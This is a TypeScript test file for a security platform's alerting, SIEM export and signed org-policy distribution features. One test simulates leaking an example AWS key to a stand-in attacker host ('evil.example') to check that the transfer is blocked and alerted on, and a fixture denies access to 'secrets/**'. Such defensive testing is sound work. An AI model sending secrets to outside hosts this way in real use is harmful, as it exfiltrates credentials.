/**
 * UAS — Alerts (SG-015), SIEM export (IF-013), org policy distribution
 * (SG-017). Loopback sockets and temp dirs only.
 */
import { createSocket } from 'node:dgram';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { loadConfig } from '../../src/infrastructure/config/index.js';
import { formatEvent, SiemExporter, toSecurityEvent } from '../../src/infrastructure/siem.js';
import { UasApiServer } from '../../src/interop/api/server.js';
import { createRuntime, guardedFetch, runContext } from '../../src/runtime/factory.js';
import { createStorage } from '../../src/runtime/storage/index.js';
import { AlertCenter, alertChannels, type Alert } from '../../src/security/alerts.js';
import { AuditLog, type AuditEntry } from '../../src/security/audit-log.js';
import { DlpFilter } from '../../src/security/dlp.js';
import { IdentityStore } from '../../src/security/identity.js';
import { KillSwitch } from '../../src/security/kill-switch.js';
import {
  OrgPolicyError,
  installOrgPolicy,
  orgPolicyLayer,
  signOrgPolicy,
  verifyOrgPolicy,
} from '../../src/security/org-policy.js';
import { createPolicyEngine } from '../../src/security/policy-engine.js';
import { ResidencyGuard } from '../../src/security/residency.js';
import { generateSigningKeys } from '../../src/security/signature.js';
import { mockProvider } from '../unit/runtime/mock-provider.js';

let root: string;
beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), 'uas-secops-'));
});
afterEach(() => rmSync(root, { recursive: true, force: true }));

const entry = (over: Partial<AuditEntry>): AuditEntry => ({
  seq: 1,
  ts: '2026-12-10T10:00:00.000Z',
  action: 'x',
  ...over,
});

describe('SG-015 unauthorized transmission alerts', () => {
  it('a DLP-blocked model call raises an alert with actor, data type, destination, and policy', async () => {
    const audit = new AuditLog({ dir: join(root, 'audit') });
    const got: Alert[] = [];
    const posted: string[] = [];
    const webhook = alertChannels([{ type: 'webhook', url: 'https://hooks.example/x' }], '', async (_u, init) => {
      posted.push(String(init?.body));
      return new Response('ok');
    });
    const center = new AlertCenter({
      audit,
      channels: [(a) => void got.push(a), ...alertChannels([{ type: 'file' }], join(root, 'alerts.jsonl')), ...webhook],
    });
    const stop = center.watch();
    const fetch = guardedFetch(
      new ResidencyGuard({ allowedEndpoints: ['https://cloud.example'], audit }),
      new DlpFilter({ policy: { actions: { secret: 'block' } }, audit }),
      async () => new Response('{}')
    );
    const leak = { method: 'POST', body: JSON.stringify({ text: 'key AKIAIOSFODNN7EXAMPLE' }) };
    await expect(
      runContext.run({ actor: 'alice' }, () => fetch('https://cloud.example/v1', leak))
    ).rejects.toBeDefined();
    await expect(runContext.run({ actor: 'bob' }, () => fetch('https://evil.example/v1', leak))).rejects.toBeDefined();
    await new Promise((r) => setTimeout(r, 20));
    stop();

    expect(got).toHaveLength(2);
    expect(got[0]).toMatchObject({
      kind: 'unauthorized-transmission',
      actor: 'alice',
      destination: 'https://cloud.example',
      policy: 'DLP (SG-011)',
    });
    expect(got[0]!.dataType).toContain('secret');
    expect(got[1]).toMatchObject({
      actor: 'bob',
      destination: 'https://evil.example',
      policy: 'data residency (IN-017)',
    });
    expect(audit.query({ action: 'alert.raised' })).toHaveLength(2);
    expect(readFileSync(join(root, 'alerts.jsonl'), 'utf8').trim().split('\n')).toHaveLength(2);
    expect(JSON.parse(posted[0]!)).toMatchObject({ actor: 'alice' });
    // The alert never carries the secret itself.
    expect(JSON.stringify(got)).not.toContain('AKIAIOSFODNN7EXAMPLE');
  });
});

describe('IF-013 SIEM export', () => {
  const blocked = entry({
    actor: 'alice',
    action: 'dlp.decision',
    target: 'https://x',
    outcome: 'block',
    context: { blocked: true },
  });

  it('events carry timestamp, actor, action, target, outcome, severity in JSON, CEF, and Syslog', () => {
    const e = toSecurityEvent(blocked);
    expect(e).toMatchObject({
      timestamp: blocked.ts,
      actor: 'alice',
      action: 'dlp.decision',
      target: 'https://x',
      outcome: 'block',
      severity: 'high',
    });
    expect(toSecurityEvent(entry({ action: 'killswitch.engage' })).severity).toBe('critical');
    expect(toSecurityEvent(entry({ action: 'tool.call', outcome: 'ok' })).severity).toBe('low');
    expect(JSON.parse(formatEvent(e, 'json'))).toMatchObject({ severity: 'high' });
    const cef = formatEvent({ ...e, target: 'a=b|c' }, 'cef');
    expect(cef).toMatch(
      /^CEF:0\|UAS\|UAS\|0\.1\.0\|dlp\.decision\|dlp\.decision\|8\|rt=\d+ suser=alice act=dlp\.decision/
    );
    expect(cef).toContain('cs1=a\\=b|c');
    expect(formatEvent(e, 'syslog')).toMatch(/^<83>1 2026-12-10T10:00:00\.000Z \S+ uas \d+ dlp\.decision - \{/);
  });

  it('sends to file, UDP, and TCP targets, filtered per event type', async () => {
    const udp = createSocket('udp4');
    const udpGot = new Promise<string>((r) => udp.once('message', (m) => r(m.toString())));
    await new Promise<void>((r) => udp.bind(0, '127.0.0.1', () => r()));
    let tcpData = '';
    let tcpEnded!: () => void;
    const tcpDone = new Promise<void>((r) => (tcpEnded = r));
    const tcpSrv = createServer((s) => {
      s.on('data', (d) => (tcpData += d.toString()));
      s.on('end', () => {
        tcpSrv.close();
        tcpEnded();
      });
    });
    await new Promise<void>((r) => tcpSrv.listen(0, '127.0.0.1', () => r()));
    const tcpPort = (tcpSrv.address() as { port: number }).port;
    const file = join(root, 'siem', 'events.jsonl');
    const siem = new SiemExporter({
      targets: [
        { format: 'json', transport: 'file', path: file, events: ['dlp.'] },
        { format: 'syslog', transport: 'udp', host: '127.0.0.1', port: (udp.address() as { port: number }).port },
        { format: 'cef', transport: 'tcp', host: '127.0.0.1', port: tcpPort, events: ['dlp.'] },
      ],
    });
    await siem.export(entry({ action: 'tool.call', outcome: 'ok' })); // file + tcp filter it out; udp gets it
    await siem.export(blocked);
    siem.close();
    await tcpDone;
    udp.close();
    expect(
      readFileSync(file, 'utf8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l).action)
    ).toEqual(['dlp.decision']);
    expect(await udpGot).toMatch(/^<86>1 .* uas \d+ tool\.call /);
    expect(tcpData).toMatch(/^CEF:0\|UAS\|UAS\|.*\|dlp\.decision\|.*\|8\|/);
  });

  it('TCP keeps one connection for many events and reconnects after the collector drops it', async () => {
    const conns: import('node:net').Socket[] = [];
    let got = '';
    const srv = createServer((s) => {
      conns.push(s);
      s.on('data', (d) => (got += d.toString()));
    });
    await new Promise<void>((r) => srv.listen(0, '127.0.0.1', () => r()));
    const port = (srv.address() as { port: number }).port;
    const siem = new SiemExporter({ targets: [{ format: 'json', transport: 'tcp', host: '127.0.0.1', port }] });
    const lines = (): number => got.trim().split('\n').filter(Boolean).length;
    const until = async (ok: () => boolean): Promise<void> => {
      for (let i = 0; i < 100 && !ok(); i++) await new Promise((r) => setTimeout(r, 20));
    };
    try {
      for (let i = 0; i < 3; i++) await siem.export(blocked);
      await until(() => lines() === 3);
      expect(conns).toHaveLength(1);
      conns[0]!.destroy(); // the collector restarts
      await new Promise((r) => setTimeout(r, 50));
      await siem.export(blocked);
      await until(() => lines() === 4);
      expect(lines()).toBe(4);
      expect(conns).toHaveLength(2);
    } finally {
      siem.close();
      for (const c of conns) c.destroy();
      await new Promise((r) => srv.close(() => r(undefined)));
    }
  });

  it('an export failure raises one alert (then stays quiet for a minute)', async () => {
    const audit = new AuditLog({ dir: join(root, 'audit') });
    const alerts: Alert[] = [];
    const center = new AlertCenter({ audit, channels: [(a) => void alerts.push(a)] });
    const siem = new SiemExporter({
      targets: [{ format: 'json', transport: 'http', url: 'https://siem.example/in' }],
      alerts: center,
      fetch: async () => new Response('down', { status: 503 }),
    });
    await siem.export(blocked);
    await siem.export(blocked);
    expect(alerts).toHaveLength(1);
    expect(alerts[0]).toMatchObject({ kind: 'export-failure', destination: 'https://siem.example/in' });
    expect(alerts[0]!.message).toContain('HTTP 503');
  });
});

describe('SG-017 org policy distribution', () => {
  const keys = generateSigningKeys();
  const orgRules = {
    mode: 'standard' as const,
    permissions: [{ name: 'no-prod-secrets', effect: 'deny' as const, kind: 'file' as const, match: 'secrets/**' }],
  };

  it('signs, verifies checksum + signature, and refuses tampering or a foreign key', () => {
    const bundle = signOrgPolicy(orgRules, 3, keys.privateKey);
    expect(verifyOrgPolicy(bundle, keys.publicKey).version).toBe(3);
    const tampered = { ...bundle, policy: { ...bundle.policy, permissions: [] } };
    expect(() => verifyOrgPolicy(tampered, keys.publicKey)).toThrow(/checksum/);
    const resummed = { ...bundle, version: 4 };
    expect(() => verifyOrgPolicy(resummed, keys.publicKey)).toThrow(/signature/);
    expect(() => verifyOrgPolicy(bundle, generateSigningKeys().publicKey)).toThrow(OrgPolicyError);
  });

  it('installs only newer versions, audits it, and merges most-restrictive with local policy', () => {
    const home = join(root, 'home');
    const audit = new AuditLog({ dir: join(root, 'audit') });
    const opts = { homeDir: home, publicKey: keys.publicKey, audit, actor: 'admin' };
    expect(installOrgPolicy(signOrgPolicy(orgRules, 2, keys.privateKey), opts).installed).toBe(true);
    expect(installOrgPolicy(signOrgPolicy({ permissions: [] }, 1, keys.privateKey), opts)).toMatchObject({
      installed: false,
      version: 2,
    });
    expect(() => installOrgPolicy({ nope: 1 }, opts)).toThrow(OrgPolicyError);
    expect(audit.query({ action: 'policy.distribute' }).map((e) => e.outcome)).toEqual(['ok', 'denied']);

    const org = orgPolicyLayer(home, keys.publicKey)!;
    const engine = createPolicyEngine({
      cwd: root,
      globalDir: join(root, 'g'),
      layers: [
        org,
        {
          name: 'runtime',
          policy: {
            permissions: [
              { name: 'all', effect: 'allow', kind: 'file' },
              { name: 'c', effect: 'allow', kind: 'command' },
            ],
          },
        },
      ],
    });
    expect(engine.evaluate({ kind: 'file', target: 'secrets/prod.env', action: 'read' }).decision).toBe('deny');
    expect(engine.evaluate({ kind: 'file', target: 'src/a.ts', action: 'read' }).decision).toBe('allow');
    expect(engine.evaluate({ kind: 'command', target: 'ls', action: 'execute' }).decision).toBe('approval-required');
  });

  it('a stored bundle that fails verification locks everything down', () => {
    const home = join(root, 'home');
    mkdirSync(home, { recursive: true });
    const bundle = signOrgPolicy(orgRules, 1, keys.privateKey);
    writeFileSync(join(home, 'org-policy.json'), JSON.stringify({ ...bundle, policy: { permissions: [] } }));
    const layer = orgPolicyLayer(home, keys.publicKey)!;
    expect(layer.name).toBe('org-invalid');
    const engine = createPolicyEngine({
      cwd: root,
      globalDir: join(root, 'g'),
      layers: [layer, { name: 'runtime', policy: { permissions: [{ name: 'all', effect: 'allow', kind: 'file' }] } }],
    });
    expect(engine.evaluate({ kind: 'file', target: 'src/a.ts', action: 'read' }).decision).toBe('deny');
  });

  it('server publishes; members pull it; the running server applies it at once', async () => {
    const home = join(root, 'server-home');
    const storage = createStorage({ backend: 'memory' });
    const runtime = createRuntime({
      provider: mockProvider({ responses: [] }),
      cwd: root,
      storage,
      config: loadConfig({
        cwd: root,
        globalDir: join(root, 'no-global'),
        env: {},
        session: { homeDir: home, orgPolicy: { publicKey: keys.publicKey } },
      }),
      audit: new AuditLog({ dir: join(root, 'audit') }),
      killSwitch: new KillSwitch({ dir: home }),
    });
    // A second project on the same server (as `serve --server` makes per workspace).
    mkdirSync(join(root, 'ws'), { recursive: true });
    const wsRuntime = createRuntime({
      provider: mockProvider({ responses: [] }),
      cwd: join(root, 'ws'),
      storage,
      config: runtime.config,
      audit: runtime.audit,
      killSwitch: new KillSwitch({ dir: home }),
    });
    const identity = new IdentityStore({ storage, audit: runtime.audit });
    const org = identity.createOrg('Acme');
    const admin = identity.createApiKey(identity.createUser({ name: 'a', role: 'admin', orgId: org.id }).id).key;
    const dev = identity.createApiKey(identity.createUser({ name: 'd', role: 'developer', orgId: org.id }).id).key;
    const server = new UasApiServer({ runtime, identity });
    const base = server.baseUrl(await server.listen());
    try {
      const bundle = signOrgPolicy({ ...orgRules, resourceLimits: { maxCostUsd: 2 } }, 5, keys.privateKey);
      const auth = (k: string) => ({ authorization: `Bearer ${k}`, 'content-type': 'application/json' });
      expect(runtime.policy.effective.mode).toBe('permissive');
      const devPost = await fetch(`${base}/api/v1/admin/org-policy`, {
        method: 'POST',
        headers: auth(dev),
        body: JSON.stringify(bundle),
      });
      expect(devPost.status).toBe(403);
      const post = await fetch(`${base}/api/v1/admin/org-policy`, {
        method: 'POST',
        headers: auth(admin),
        body: JSON.stringify(bundle),
      });
      expect(post.status).toBe(201);
      expect(runtime.policy.effective.mode).toBe('standard'); // applied without restart
      expect(wsRuntime.policy.effective.mode).toBe('standard'); // other projects too
      expect(runtime.usage().limits.maxCostUsd).toBe(2); // budget limits too
      expect(wsRuntime.usage().limits.maxCostUsd).toBe(2);

      const { pullOrgPolicy } = await import('../../src/security/org-policy.js');
      const memberHome = join(root, 'member-home');
      const pulled = await pullOrgPolicy(`${base}/api/v1/org/policy`, {
        homeDir: memberHome,
        publicKey: keys.publicKey,
        token: dev,
      });
      expect(pulled).toMatchObject({ installed: true, version: 5 });
      expect(orgPolicyLayer(memberHome, keys.publicKey)?.name).toBe('org');
    } finally {
      await server.close();
      runtime.close();
      wsRuntime.close();
    }
  });
});
